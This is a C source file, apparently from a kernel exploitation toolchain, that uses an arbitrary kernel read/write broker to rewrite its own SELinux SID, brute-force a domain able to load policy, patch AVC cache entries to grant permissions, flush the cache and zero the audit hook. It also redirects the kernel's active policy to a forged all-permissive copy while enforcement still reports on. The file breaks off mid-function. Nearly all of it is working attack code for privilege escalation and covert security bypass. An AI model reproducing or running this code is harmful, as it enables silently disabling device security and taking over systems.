/* sid_probe: find a SELinux domain (by SID) that is permitted to write the
 * runtime policy loader, then load a patched policy from it.
 *
 * Modes
 *   sid_probe --try   <P_start_hex> <sid> <policy_path|->
 *   sid_probe --sweep <P_start_hex> <policy_path>
 *
 * P_start_hex is the address of a live task_struct's embedded tasks list_head
 * (task + 0x710).  Only 8/4-byte reads are issued so no request can cross a
 * page boundary.
 *
 * --try exit codes: 0 loader open (and full policy write) succeeded,
 *                   1 open denied, 2 walk failure, 3 broker failure,
 *                   4 policy write failure, 7 connect, 8 environment, 9 usage.
 *
 * --sweep prints one line per candidate SID plus "WINNER <sid>" on success.
 */
#define _GNU_SOURCE
#include "krw_broker.h"

#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/random.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <unistd.h>

#define SELINUX_LOAD_PATH "/sys/fs/selinux/load"
#define TASK_PID_REL 0x108ULL   /* 0x818 - 0x710 */
#define TASK_CRED_REL 0x2c8ULL  /* 0x9d8 - 0x710 */
#define CRED_SECURITY_OFF 0x78ULL
#define MAX_SIDS 512
#define MAX_TASKS 800

static uint64_t g_sequence = 1;

static int nibble(char ch) {
    if (ch >= '0' && ch <= '9') return ch - '0';
    if (ch >= 'a' && ch <= 'f') return ch - 'a' + 10;
    if (ch >= 'A' && ch <= 'F') return ch - 'A' + 10;
    return -1;
}

static int parse_cookie(const char *text, uint64_t cookie[2]) {
    if (!text || strlen(text) != 32U) return -1;
    for (unsigned half = 0; half < 2U; ++half) {
        uint64_t value = 0;
        for (unsigned i = 0; i < 16U; ++i) {
            int digit = nibble(text[half * 16U + i]);
            if (digit < 0) return -1;
            value = (value << 4) | (unsigned)digit;
        }
        cookie[half] = value;
    }
    return 0;
}

static int connect_broker(void) {
    const char *name = getenv("GHOSTLOCK_KRW_SOCKET");
    size_t name_length = name ? strlen(name) : 0;
    if (!name_length || name_length >= sizeof(((struct sockaddr_un *)0)->sun_path) - 1U) {
        errno = EINVAL;
        return -1;
    }
    int fd = socket(AF_UNIX, SOCK_SEQPACKET | SOCK_CLOEXEC, 0);
    if (fd < 0) return -1;
    struct sockaddr_un address;
    memset(&address, 0, sizeof(address));
    address.sun_family = AF_UNIX;
    memcpy(address.sun_path + 1, name, name_length);
    socklen_t length = (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1U + name_length);
    if (connect(fd, (const struct sockaddr *)&address, length)) {
        int saved = errno;
        close(fd);
        errno = saved;
        return -1;
    }
    return fd;
}

static int broker_call(const uint64_t cookie[2], uint16_t op, uint64_t address,
                       const void *compare, const void *value, uint32_t length,
                       struct tas305_krw_response *out) {
    int fd = connect_broker();
    if (fd < 0) return -1;
    struct tas305_krw_request request;
    memset(&request, 0, sizeof(request));
    request.magic = TAS305_KRW_MAGIC;
    request.version = TAS305_KRW_VERSION;
    request.op = op;
    request.sequence = ++g_sequence;
    request.cookie[0] = cookie[0];
    request.cookie[1] = cookie[1];
    request.address = address;
    request.length = length;
    if (compare) memcpy(request.compare, compare, length);
    if (value) memcpy(request.value, value, length);
    ssize_t sent;
    do sent = send(fd, &request, sizeof(request), MSG_NOSIGNAL);
    while (sent < 0 && errno == EINTR);
    if (sent != (ssize_t)sizeof(request)) {
        close(fd);
        return -1;
    }
    struct iovec iov = {.iov_base = out, .iov_len = sizeof(*out)};
    struct msghdr msg = {.msg_iov = &iov, .msg_iovlen = 1};
    ssize_t got;
    do got = recvmsg(fd, &msg, 0);
    while (got < 0 && errno == EINTR);
    if (got != (ssize_t)sizeof(*out)) {
        close(fd);
        return -1;
    }
    close(fd);
    if (out->magic != TAS305_KRW_MAGIC || out->version != TAS305_KRW_VERSION ||
        out->op != op || out->sequence != request.sequence)
        return -1;
    return out->status;
}

static int read_mem(const uint64_t cookie[2], uint64_t address, void *buffer,
                    uint32_t length) {
    struct tas305_krw_response response;
    memset(&response, 0, sizeof(response));
    if (broker_call(cookie, TAS305_KRW_READ, address, NULL, NULL, length, &response))
        return -1;
    if (response.length != length) return -1;
    memcpy(buffer, response.value, length);
    return 0;
}

static int read_u64(const uint64_t cookie[2], uint64_t address, uint64_t *value) {
    return read_mem(cookie, address, value, sizeof(*value));
}

static int read_u32(const uint64_t cookie[2], uint64_t address, uint32_t *value) {
    return read_mem(cookie, address, value, sizeof(*value));
}

static int write_cmp(const uint64_t cookie[2], uint64_t address,
                     const void *compare, const void *value, uint32_t length) {
    struct tas305_krw_response response;
    memset(&response, 0, sizeof(response));
    return broker_call(cookie, TAS305_KRW_WRITE_CMP, address, compare, value, length,
                       &response) ? -1 : 0;
}

/* Walk the global task list and report (pid, sid) pairs.  Returns the number of
 * tasks inspected, or -1 when the broker fails. */
static int walk_tasks(const uint64_t cookie[2], uint64_t start,
                      uint32_t *sids, unsigned *sid_count, int verbose) {
    uint64_t node = start;
    int inspected = 0;
    unsigned consecutive_failures = 0;
    for (int i = 0; i < MAX_TASKS; ++i) {
        uint64_t next = 0;
        uint32_t pid = 0;
        if (read_u64(cookie, node, &next) || read_u32(cookie, node + TASK_PID_REL, &pid)) {
            if (++consecutive_failures > 3) return inspected;
            node = next;
            continue;
        }
        consecutive_failures = 0;
        ++inspected;
        uint64_t cred = 0, tsec = 0;
        uint32_t sid = 0;
        if (!read_u64(cookie, node + TASK_CRED_REL, &cred) &&
            !read_u64(cookie, cred + CRED_SECURITY_OFF, &tsec) &&
            !read_u32(cookie, tsec + 4U, &sid)) {
            int seen = 0;
            for (unsigned k = 0; k < *sid_count; ++k)
                if (sids[k] == sid) { seen = 1; break; }
            if (!seen && *sid_count < MAX_SIDS) sids[(*sid_count)++] = sid;
            if (verbose) printf("TASK pid=%u sid=%u\n", pid, sid);
        }
        if (!next || next == start) break;
        node = next;
    }
    return inspected;
}

static unsigned char *load_policy_file(const char *path, size_t *size_out) {
    if (!path || strcmp(path, "-") == 0) {
        *size_out = 0;
        return NULL;
    }
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) return NULL;
    struct stat st;
    if (fstat(fd, &st) || st.st_size <= 0) {
        close(fd);
        return NULL;
    }
    size_t size = (size_t)st.st_size;
    unsigned char *bytes = malloc(size);
    if (!bytes) {
        close(fd);
        return NULL;
    }
    size_t off = 0;
    while (off < size) {
        ssize_t got = read(fd, bytes + off, size - off);
        if (got <= 0) {
            close(fd);
            free(bytes);
            return NULL;
        }
        off += (size_t)got;
    }
    close(fd);
    *size_out = size;
    return bytes;
}

static int try_mode(uint64_t start, unsigned target, const char *policy_path) {
    size_t policy_size = 0;
    unsigned char *policy = load_policy_file(policy_path, &policy_size);
    int need_policy = policy_path && strcmp(policy_path, "-") != 0;
    if (need_policy && !policy) return 8;

    uint64_t cookie[2];
    if (parse_cookie(getenv("GHOSTLOCK_KRW_COOKIE"), cookie)) {
        free(policy);
        return 8;
    }
    uint64_t seed = 0;
    if (getrandom(&seed, sizeof(seed), 0) != (ssize_t)sizeof(seed) || !seed) {
        free(policy);
        return 8;
    }
    g_sequence = seed;

    { int probe = connect_broker(); if (probe < 0) { free(policy); return 7; } close(probe); }
    uint32_t sids[MAX_SIDS];
    unsigned sid_count = 0;
    pid_t self = getpid();
    uint64_t node = start;
    uint64_t self_tsec = 0;
    unsigned failures = 0;
    for (int i = 0; i < MAX_TASKS && !self_tsec; ++i) {
        uint64_t next = 0;
        uint32_t pid = 0;
        if (read_u64(cookie, node, &next) || read_u32(cookie, node + TASK_PID_REL, &pid)) {
            if (++failures > 3) break;
            node = next;
            continue;
        }
        failures = 0;
        if ((pid_t)pid == self) {
            uint64_t cred = 0;
            if (!read_u64(cookie, node + TASK_CRED_REL, &cred))
                (void)read_u64(cookie, cred + CRED_SECURITY_OFF, &self_tsec);
            break;
        }
        if (!next || next == start) break;
        node = next;
    }
    (void)sids;
    (void)sid_count;
    if (!self_tsec) {
        free(policy);
        return 2;
    }
    unsigned char current[8], next_value[8];
    if (read_mem(cookie, self_tsec, current, sizeof(current))) {
        free(policy);
        return 3;
    }
    memcpy(next_value, current, sizeof(next_value));
    uint32_t sid32 = (uint32_t)target;
    memcpy(next_value + 4, &sid32, sizeof(sid32));
    if (write_cmp(cookie, self_tsec, current, next_value, sizeof(current))) {
        free(policy);
        return 3;
    }

    int load_fd = open(SELINUX_LOAD_PATH, O_WRONLY | O_CLOEXEC);
    if (load_fd < 0) {
        free(policy);
        return 1;
    }
    if (!policy) {
        close(load_fd);
        return 0;
    }
    size_t written = 0;
    while (written < policy_size) {
        ssize_t got = write(load_fd, policy + written, policy_size - written);
        if (got <= 0) {
            close(load_fd);
            free(policy);
            return 4;
        }
        written += (size_t)got;
    }
    close(load_fd);
    free(policy);
    return 0;
}

static int sweep_mode(uint64_t start, const char *policy_path, const char *self_path) {
    uint64_t cookie[2];
    if (parse_cookie(getenv("GHOSTLOCK_KRW_COOKIE"), cookie)) return 8;
    uint64_t seed = 0;
    if (getrandom(&seed, sizeof(seed), 0) != (ssize_t)sizeof(seed) || !seed) return 8;
    g_sequence = seed;
    { int probe = connect_broker(); if (probe < 0) return 7; close(probe); }
    uint32_t sids[MAX_SIDS];
    unsigned sid_count = 0;
    int inspected = walk_tasks(cookie, start, sids, &sid_count, 0);
    printf("INSPECTED %d UNIQUE_SIDS %u\n", inspected, sid_count);
    for (unsigned i = 0; i < sid_count; ++i) printf("SID %u\n", sids[i]);
    fflush(stdout);
    for (unsigned i = 0; i < sid_count; ++i) {
        char sid_text[16];
        snprintf(sid_text, sizeof(sid_text), "%u", sids[i]);
        char start_text[24];
        snprintf(start_text, sizeof(start_text), "0x%llx", (unsigned long long)start);
        pid_t child = fork();
        if (child < 0) continue;
        if (child == 0) {
            char *const argv[] = {(char *)self_path, (char *)"--try", start_text, sid_text,
                                  (char *)policy_path, NULL};
            execv(self_path, argv);
            _exit(11);
        }
        int status = 0;
        if (waitpid(child, &status, 0) != child) continue;
        int code = WIFEXITED(status) ? WEXITSTATUS(status) : -1;
        printf("TRY sid=%u rc=%d\n", sids[i], code);
        fflush(stdout);
        if (code == 0) {
            printf("WINNER %u\n", sids[i]);
            return 0;
        }
    }
    printf("NO_WINNER\n");
    return 1;
}

static int find_self_tsec_fast(const uint64_t cookie[2], uint64_t start, uint64_t *out) {
    pid_t self = getpid();
    uint64_t node = start;
    unsigned failures = 0;
    for (int i = 0; i < MAX_TASKS; ++i) {
        uint64_t next = 0;
        uint32_t pid = 0;
        if (read_u64(cookie, node, &next) || read_u32(cookie, node + TASK_PID_REL, &pid)) {
            if (++failures > 3) return -1;
            node = next;
            continue;
        }
        failures = 0;
        if ((pid_t)pid == self) {
            uint64_t cred = 0;
            if (read_u64(cookie, node + TASK_CRED_REL, &cred)) return -1;
            return read_u64(cookie, cred + CRED_SECURITY_OFF, out);
        }
        if (!next || next == start) return -1;
        node = next;
    }
    return -1;
}

/* Sweep a SID range inside one process: the broker accepts one request per
 * connection, so a fresh connection is created for every access and the SID
 * change never strands an open descriptor. */
static int range_mode(uint64_t start, unsigned lo, unsigned hi, const char *policy_path) {
    uint64_t cookie[2];
    if (parse_cookie(getenv("GHOSTLOCK_KRW_COOKIE"), cookie)) return 8;
    uint64_t seed = 0;
    if (getrandom(&seed, sizeof(seed), 0) != (ssize_t)sizeof(seed) || !seed) return 8;
    g_sequence = seed;
    { int probe = connect_broker(); if (probe < 0) return 7; close(probe); }
    uint64_t tsec = 0;
    if (find_self_tsec_fast(cookie, start, &tsec) || !tsec) return 2;
    printf("SELF_TSEC 0x%llx RANGE %u..%u\n", (unsigned long long)tsec, lo, hi);
    for (unsigned sid = lo; sid <= hi; ++sid) {
        unsigned char current[8], next_value[8];
        if (read_mem(cookie, tsec, current, sizeof(current))) {
            printf("READ_FAIL sid=%u\n", sid);
            return 3;
        }
        memcpy(next_value, current, sizeof(next_value));
        uint32_t sid32 = sid;
        memcpy(next_value + 4, &sid32, sizeof(sid32));
        if (write_cmp(cookie, tsec, current, next_value, sizeof(current))) {
            printf("PATCH_FAIL sid=%u\n", sid);
            return 3;
        }
        int fd = open(SELINUX_LOAD_PATH, O_WRONLY | O_CLOEXEC);
        if (fd >= 0) {
            printf("OPEN_OK sid=%u\n", sid);
            if (!policy_path || strcmp(policy_path, "-") == 0) {
                close(fd);
                return 0;
            }
            size_t policy_size = 0;
            unsigned char *policy = load_policy_file(policy_path, &policy_size);
            if (!policy) {
                close(fd);
                return 8;
            }
            size_t written = 0;
            while (written < policy_size) {
                ssize_t got = write(fd, policy + written, policy_size - written);
                if (got <= 0) break;
                written += (size_t)got;
            }
            close(fd);
            free(policy);
            printf("LOAD written=%zu of %zu\n", written, policy_size);
            return written == policy_size ? 0 : 4;
        }
        if (sid == lo || (sid % 200) == 0) {
            printf("PROGRESS sid=%u\n", sid);
            fflush(stdout);
        }
    }
    printf("NO_WINNER\n");
    return 1;
}
/* Read-only AVC cache reconnaissance: dump a window of selinux_state and
 * report 64-bit words that look like linear-map pointers together with the
 * first u32 of their target (avc_cache_threshold is 512 by default). */
static int avc_mode(uint64_t state_addr, unsigned window) {
    uint64_t cookie[2];
    if (parse_cookie(getenv("GHOSTLOCK_KRW_COOKIE"), cookie)) return 8;
    uint64_t seed = 0;
    if (getrandom(&seed, sizeof(seed), 0) != (ssize_t)sizeof(seed) || !seed) return 8;
    g_sequence = seed;
    { int probe = connect_broker(); if (probe < 0) return 7; close(probe); }
    if (window > 512) window = 512;
    static unsigned char buf[512];
    if (read_mem(cookie, state_addr, buf, window)) {
        printf("STATE_READ_FAIL\n");
        return 3;
    }
    printf("STATE 0x%llx\n", (unsigned long long)state_addr);
    for (unsigned i = 0; i + 8 <= window; i += 8) {
        uint64_t value;
        memcpy(&value, buf + i, sizeof(value));
        if (value < 0xffffff8000000000ULL || value >= 0xffffffc000000000ULL) continue;
        uint32_t head = 0;
        int ok = read_mem(cookie, value, &head, sizeof(head)) == 0;
        printf("PTR off=0x%02x value=0x%llx read=%d head=0x%08x\n", i,
               (unsigned long long)value, ok, head);
    }
    return 0;
}
/* Enumerate the AVC cache: avc+0x08 is slots[512] of hlist heads, each node has
 * ssid@0x00 tsid@0x04 tclass@0x08 allowed@0x0c list.next@0x28. */
static int scanavc_mode(uint64_t avc, unsigned ssid_filter, int verbose) {
    uint64_t cookie[2];
    if (parse_cookie(getenv("GHOSTLOCK_KRW_COOKIE"), cookie)) return 8;
    uint64_t seed = 0;
    if (getrandom(&seed, sizeof(seed), 0) != (ssize_t)sizeof(seed) || !seed) return 8;
    g_sequence = seed;
    uint32_t threshold = 0;
    if (read_mem(cookie, avc, &threshold, sizeof(threshold))) return 3;
    printf("AVC 0x%llx THRESHOLD %u\n", (unsigned long long)avc, threshold);
    unsigned total = 0, matched = 0;
    for (unsigned bucket = 0; bucket < 512; ++bucket) {
        uint64_t node = 0;
        if (read_mem(cookie, avc + 8U + (uint64_t)bucket * 8U, &node, sizeof(node))) continue;
        for (unsigned depth = 0; node && depth < 64; ++depth) {
            uint32_t ssid = 0, tsid = 0, allowed = 0, tclass32 = 0;
            uint16_t tclass = 0;
            uint64_t next = 0;
            if (read_u64(cookie, node, &next) || read_u32(cookie, node + 0x20, &ssid) ||
                read_u32(cookie, node + 0x24, &tsid) ||
                read_u32(cookie, node + 0x28, &tclass32) ||
                read_u32(cookie, node + 0x2c, &allowed))
                break;
            tclass = (uint16_t)(tclass32 & 0xffffU);
            ++total;
            if (!ssid_filter || ssid == ssid_filter) {
                ++matched;
                printf("NODE b=%u node=0x%llx ssid=%u tsid=%u tclass=%u allowed=0x%08x next=0x%llx\n",
                       bucket, (unsigned long long)node, ssid, tsid, tclass, allowed,
                       (unsigned long long)next);
            } else if (verbose > 1) {
                printf("ONODE b=%u node=0x%llx ssid=%u tsid=%u tclass=%u allowed=0x%08x\n",
                       bucket, (unsigned long long)node, ssid, tsid, tclass, allowed);
            }
            node = next;
        }
    }
    printf("TOTAL %u MATCHED %u\n", total, matched);
    return 0;
}
/* Grant: find the first AVC node matching (ssid,tclass) whose allowed mask is
 * still zero and replace its allowed u32 with the supplied mask.  The previous
 * mask is printed so the same command can be used in reverse for rollback. */
static int grant_mode(uint64_t avc, unsigned ssid_filter, unsigned tsid_filter, unsigned tclass_filter,
                      uint32_t new_allowed) {
    uint64_t cookie[2];
    if (parse_cookie(getenv("GHOSTLOCK_KRW_COOKIE"), cookie)) return 8;
    uint64_t seed = 0;
    if (getrandom(&seed, sizeof(seed), 0) != (ssize_t)sizeof(seed) || !seed) return 8;
    g_sequence = seed;
    for (unsigned bucket = 0; bucket < 512; ++bucket) {
        uint64_t node = 0;
        if (read_mem(cookie, avc + 8U + (uint64_t)bucket * 8U, &node, sizeof(node))) continue;
        for (unsigned depth = 0; node && depth < 64; ++depth) {
            uint32_t ssid = 0, tsid = 0, allowed = 0, tclass32 = 0;
            uint16_t tclass = 0;
            uint64_t next = 0;
            if (read_u64(cookie, node, &next) || read_u32(cookie, node + 0x20, &ssid) ||
                read_u32(cookie, node + 0x24, &tsid) ||
                read_u32(cookie, node + 0x28, &tclass32) ||
                read_u32(cookie, node + 0x2c, &allowed))
                break;
            tclass = (uint16_t)(tclass32 & 0xffffU);
            if (ssid == ssid_filter && tclass == tclass_filter && (!tsid_filter || tsid == tsid_filter)) {
                uint32_t after = 0, verify = 0;
                if (write_cmp(cookie, node + 0x2c, &allowed, &new_allowed, sizeof(allowed))) {
                    printf("GRANT_WRITE_FAIL node=0x%llx\n", (unsigned long long)node);
                    return 3;
                }
                if (read_mem(cookie, node + 0x2c, &verify, sizeof(verify))) {
                    printf("GRANT_VERIFY_FAIL node=0x%llx\n", (unsigned long long)node);
                    return 3;
                }
                after = verify;
                printf("GRANT node=0x%llx bucket=%u ssid=%u tsid=%u tclass=%u before=0x%08x after=0x%08x\n",
                       (unsigned long long)node, bucket, ssid, tsid, tclass, allowed, after);
                return after == new_allowed ? 0 : 5;
            }
            node = next;
        }
    }
    printf("GRANT_NO_MATCH ssid=%u tsid=%u tclass=%u\n", ssid_filter, tsid_filter, tclass_filter);
    return 1;
}
/* Grant every cached node of (ssid, tclass-or-any): one pass, full receipt. */
static int grantall_mode(uint64_t avc, unsigned ssid_filter, unsigned tclass_filter,
                         uint32_t new_allowed) {
    uint64_t cookie[2];
    if (parse_cookie(getenv("GHOSTLOCK_KRW_COOKIE"), cookie)) return 8;
    uint64_t seed = 0;
    if (getrandom(&seed, sizeof(seed), 0) != (ssize_t)sizeof(seed) || !seed) return 8;
    g_sequence = seed;
    unsigned matched = 0, patched = 0, failed = 0;
    for (unsigned bucket = 0; bucket < 512; ++bucket) {
        uint64_t node = 0;
        if (read_mem(cookie, avc + 8U + (uint64_t)bucket * 8U, &node, sizeof(node))) continue;
        for (unsigned depth = 0; node && depth < 64; ++depth) {
            uint32_t ssid = 0, tsid = 0, allowed = 0, tclass32 = 0;
            uint16_t tclass = 0;
            uint64_t next = 0;
            if (read_u64(cookie, node, &next) || read_u32(cookie, node + 0x20, &ssid)) break;
            if (ssid != ssid_filter) { node = next; continue; }
            if (read_u32(cookie, node + 0x24, &tsid) ||
                read_u32(cookie, node + 0x28, &tclass32) ||
                read_u32(cookie, node + 0x2c, &allowed))
                break;
            tclass = (uint16_t)(tclass32 & 0xffffU);
            if (!tclass_filter || tclass == tclass_filter) {
                ++matched;
                if (allowed != new_allowed) {
                    uint32_t verify = 0;
                    if (write_cmp(cookie, node + 0x2c, &allowed, &new_allowed, sizeof(allowed)) ||
                        read_mem(cookie, node + 0x2c, &verify, sizeof(verify)) ||
                        verify != new_allowed) {
                        ++failed;
                    } else {
                        ++patched;
                    }
                    printf("RECEIPT node=0x%llx b=%u tsid=%u tclass=%u before=0x%08x after=0x%08x\n",
                           (unsigned long long)node, bucket, tsid, tclass, allowed, new_allowed);
                }
            }
            node = next;
        }
    }
    printf("GRANTALL ssid=%u tclass=%u matched=%u patched=%u failed=%u mask=0x%08x\n",
           ssid_filter, tclass_filter, matched, patched, failed, new_allowed);
    return failed ? 5 : 0;
}
/* Retag: rewrite the first cached node of the bucket that hash(ssid,tsid,tclass)
 * selects so it carries exactly that key and a full allow mask.  The node stays
 * in its own chain, so the hash list remains consistent; only the key changes.
 * Four compare-guarded 4-byte writes, each verified by read-back. */
static int retag_mode(uint64_t avc, unsigned ssid, unsigned tsid, unsigned tclass,
                      uint32_t mask) {
    uint64_t cookie[2];
    if (parse_cookie(getenv("GHOSTLOCK_KRW_COOKIE"), cookie)) return 8;
    uint64_t seed = 0;
    if (getrandom(&seed, sizeof(seed), 0) != (ssize_t)sizeof(seed) || !seed) return 8;
    g_sequence = seed;
    unsigned bucket = (ssid ^ (tsid << 2) ^ (tclass << 4)) & 511U;
    printf("RETAG bucket=%u target ssid=%u tsid=%u tclass=%u mask=0x%08x\n", bucket, ssid,
           tsid, tclass, mask);
    uint64_t node = 0;
    if (read_mem(cookie, avc + 8U + (uint64_t)bucket * 8U, &node, sizeof(node)) || !node) {
        printf("RETAG_EMPTY_BUCKET bucket=%u\n", bucket);
        return 1;
    }
    uint32_t old_ssid = 0, old_tsid = 0, old_tclass = 0, old_allowed = 0;
    if (read_u32(cookie, node + 0x20, &old_ssid) || read_u32(cookie, node + 0x24, &old_tsid) ||
        read_u32(cookie, node + 0x28, &old_tclass) || read_u32(cookie, node + 0x2c, &old_allowed)) {
        printf("RETAG_READ_FAIL node=0x%llx\n", (unsigned long long)node);
        return 3;
    }
    printf("RETAG_DONOR node=0x%llx before ssid=%u tsid=%u tclass=%u allowed=0x%08x\n",
           (unsigned long long)node, old_ssid, old_tsid, old_tclass, old_allowed);
    uint32_t want_ssid = ssid, want_tsid = tsid, want_tclass = tclass;
    uint32_t check = 0;
    if (write_cmp(cookie, node + 0x20, &old_ssid, &want_ssid, 4) ||
        write_cmp(cookie, node + 0x24, &old_tsid, &want_tsid, 4) ||
        write_cmp(cookie, node + 0x28, &old_tclass, &want_tclass, 4) ||
        write_cmp(cookie, node + 0x2c, &old_allowed, &mask, 4)) {
        printf("RETAG_WRITE_FAIL node=0x%llx\n", (unsigned long long)node);
        return 3;
    }
    if (read_u32(cookie, node + 0x20, &check) || check != want_ssid ||
        read_u32(cookie, node + 0x24, &check) || check != want_tsid ||
        read_u32(cookie, node + 0x28, &check) || check != want_tclass ||
        read_u32(cookie, node + 0x2c, &check) || check != mask) {
        printf("RETAG_VERIFY_FAIL node=0x%llx\n", (unsigned long long)node);
        return 5;
    }
    printf("RETAG_OK node=0x%llx bucket=%u\n", (unsigned long long)node, bucket);
    return 0;
}
/* Fake-policydb permissive redirect (same construction as the LIO-AN00 port):
 * copy the real selinux_policy into permanent image .bss padding, inject a
 * dense permissive ebitmap over every primary type, pre-flush the AVC, then
 * point selinux_state.policy at the fake.  Enforcement state itself is not
 * touched, so /sys/fs/selinux/enforce keeps reporting 1. */
#define PERM_STATE_OFF   0x03e12ac8ULL
#define PERM_POLICY_OFF  0x50ULL /* verified at runtime: candidates 0x58/0x50/0x48/0x60 */
#define PERM_AVC_OFF     0x03d6f5b8ULL
#define PERM_AUDIT_OFF   0x03d51540ULL
#define PERM_AVC_SLOTS_OFF 8ULL
#define PERM_AVC_ACTIVE_OFF 0x180cULL
#define PERM_NODES_OFF   0x808ULL

static int pemit_chunk(const uint64_t cookie[2], uint64_t dst, const unsigned char *src,
                       size_t len) {
    static unsigned char cur[256];
    for (size_t off = 0; off < len; off += 256) {
        size_t n = (len - off > 256) ? 256 : len - off;
        if (read_mem(cookie, dst + off, cur, (uint32_t)n)) return -1;
        if (write_cmp(cookie, dst + off, cur, src + off, (uint32_t)n)) return -1;
        if (read_mem(cookie, dst + off, cur, (uint32_t)n)) return -1;
        if (memcmp(cur, src + off, n)) return -1;
    }
    return 0;
}

static int permissive_mode(uint64_t text_base, uint64_t scratch_off) {
    uint64_t cookie[2];
    if (parse_cookie(getenv("GHOSTLOCK_KRW_COOKIE"), cookie)) return 8;
    uint64_t seed = 0;
    if (getrandom(&seed, sizeof(seed), 0) != (ssize_t)sizeof(seed) || !seed) return 8;
    g_sequence = seed;

    uint64_t state = text_base + PERM_STATE_OFF;
    uint64_t avc = text_base + PERM_AVC_OFF;
    uint64_t audit = text_base + PERM_AUDIT_OFF;
    uint64_t scratch = text_base + scratch_off;

    uint64_t real_policy = 0;
    static unsigned char buf[0x800];
    uint32_t nprim = 0, highbit = 0;
    uint64_t real_sidtab = 0;
    uint64_t policy_off_used = 0;
    {
        static const uint64_t cands[] = {0x58ULL, 0x50ULL, 0x60ULL, 0x48ULL, 0x68ULL, 0x70ULL};
        for (unsigned ci = 0; ci < sizeof(cands) / sizeof(cands[0]); ++ci) {
            uint64_t cand = 0;
            if (read_u64(cookie, state + cands[ci], &cand)) continue;
            if (cand < 0xffffff8000000000ULL || cand >= 0xffffffc000000000ULL) continue;
            if (read_mem(cookie, cand, buf, sizeof(buf))) continue;
            uint32_t np = 0, hb = 0;
            uint64_t st = 0;
            memcpy(&np, buf + 0x70, 4);
            memcpy(&st, buf, 8);
            memcpy(&hb, buf + 0x240, 4);
            if (np < 200 || np > 8192 || st < 0xffffff8000000000ULL) continue;
            real_policy = cand;
            policy_off_used = cands[ci];
            nprim = np;
            real_sidtab = st;
            highbit = hb;
            break;
        }
        if (!real_policy) {
            printf("PERM_FAIL no_policy_field\n");
            return 3;
        }
    }
    printf("PERM_INFO policy_off=0x%llx real_policy=0x%llx sidtab=0x%llx nprim=%u real_highbit=%u scratch=0x%llx\n",
           (unsigned long long)policy_off_used, (unsigned long long)real_policy, (unsigned long long)real_sidtab, nprim, highbit,
           (unsigned long long)scratch);
    if (nprim < 200 || nprim > 8192 || real_sidtab < 0xffffff8000000000ULL) {
        printf("PERM_FAIL implausible_policydb\n");
        return 4;
    }
    /* scratch must be all zero before use */
    {
        static unsigned char z[64];
        for (unsigned i = 0; i < 4; ++i) {
            if (read_mem(cookie, scratch + i * 64U, z, sizeof(z))) return 3;
            for (unsigned k = 0; k < sizeof(z); ++k)
                if (z[k]) { printf("PERM_FAIL scratch_not_free off=0x%x\n", i * 64); return 5; }
        }
    }
    uint32_t nn = (nprim + 383U) / 384U;
    if (nn > 12U) nn = 12U;
    uint64_t node_base = scratch + PERM_NODES_OFF;
    /* build nodes */
    static unsigned char nodes[12 * 0x40];
    memset(nodes, 0, sizeof(nodes));
    for (uint32_t i = 0; i < nn; ++i) {
        unsigned char *e = nodes + i * 0x40U;
        uint64_t next = (i + 1U < nn) ? (node_base + (uint64_t)(i + 1U) * 0x40U) : 0ULL;
        memcpy(e + 0x00, &next, 8);
        uint32_t start = i * 384U;
        for (unsigned u = 0; u < 6; ++u) {
            uint64_t w = ~0ULL;
            uint32_t top = nprim - start;
            if (top >= 384U) {
                /* full word */
            } else if (u * 64U >= top) {
                w = 0;
            } else if ((u + 1U) * 64U <= top) {
                /* full word */
            } else {
                w = (top % 64U) == 0U ? ~0ULL : ((1ULL << (top % 64U)) - 1ULL);
            }
            memcpy(e + 0x08 + u * 8, &w, 8);
        }
        uint64_t sb = start;
        memcpy(e + 0x38, &sb, 8);
    }
    /* write fake: sidtab at +0, policydb copy at +8 */
    unsigned char z8[8] = {0};
    if (write_cmp(cookie, scratch, z8, &real_sidtab, 8)) {
        printf("PERM_FAIL sidtab_write\n");
        return 3;
    }

    if (pemit_chunk(cookie, scratch + 8, buf + 8, 0x800 - 8)) {
        printf("PERM_FAIL policydb_copy\n");
        return 3;
    }
    if (pemit_chunk(cookie, node_base, nodes, (size_t)nn * 0x40U)) {
        printf("PERM_FAIL node_write\n");
        return 3;
    }
    /* patch the fake ebitmap: maps @ scratch+0x238, highbit @ scratch+0x240 */
    uint64_t maps = node_base;
    uint32_t top_bit = nn * 384U;
    if (write_cmp(cookie, scratch + 0x238, buf + 0x238, &maps, 8)) {
        printf("PERM_FAIL maps_patch\n");
        return 3;
    }
    if (write_cmp(cookie, scratch + 0x240, buf + 0x240, &top_bit, 4)) {
        printf("PERM_FAIL highbit_patch\n");
        return 3;
    }
    (void)audit; (void)avc;

    /* redirect */
    if (write_cmp(cookie, state + PERM_POLICY_OFF, &real_policy, &scratch, 8)) {
        printf("PERM_FAIL redirect\n");
        return 3;
    }
    uint64_t now = 0;
    if (read_u64(cookie, state + PERM_POLICY_OFF, &now)) return 3;
    printf("PERM_REDIRECT state.policy 0x%llx -> 0x%llx readback=0x%llx nprim=%u nodes=%u %s\n",
           (unsigned long long)real_policy, (unsigned long long)scratch,
           (unsigned long long)now, nprim, nn, now == scratch ? "OK" : "MISMATCH");
    return now == scratch ? 0 : 6;
}
/* Flush the AVC decision cache page-safely: 8-byte compare-writes never cross a
 * 4 KiB boundary, so every slot actually reaches zero. */
static int avcflush_mode(uint64_t text_base) {
    uint64_t cookie[2];
    if (parse_cookie(getenv("GHOSTLOCK_KRW_COOKIE"), cookie)) return 8;
    uint64_t seed = 0;
    if (getrandom(&seed, sizeof(seed), 0) != (ssize_t)sizeof(seed) || !seed) return 8;
    g_sequence = seed;
    uint64_t avc = text_base + PERM_AVC_OFF;
    uint64_t audit = text_base + PERM_AUDIT_OFF;
    uint64_t zero = 0;
    if (write_cmp(cookie, audit, &(uint64_t){0}, &zero, 8))
        printf("FLUSH audit_write_failed\n");
    uint32_t big = 0x0f000000U, cur = 0;
    if (read_mem(cookie, avc, &cur, 4) == 0 && cur != big &&
        write_cmp(cookie, avc, &cur, &big, 4))
        printf("FLUSH threshold_failed cur=0x%x\n", cur);
    unsigned zeroed = 0, failed = 0;
    for (unsigned i = 0; i < 512; ++i) {
        uint64_t slot = avc + 8U + (uint64_t)i * 8U;
        uint64_t head = 0;
        if (read_mem(cookie, slot, &head, 8)) { ++failed; continue; }
        if (!head) { ++zeroed; continue; }
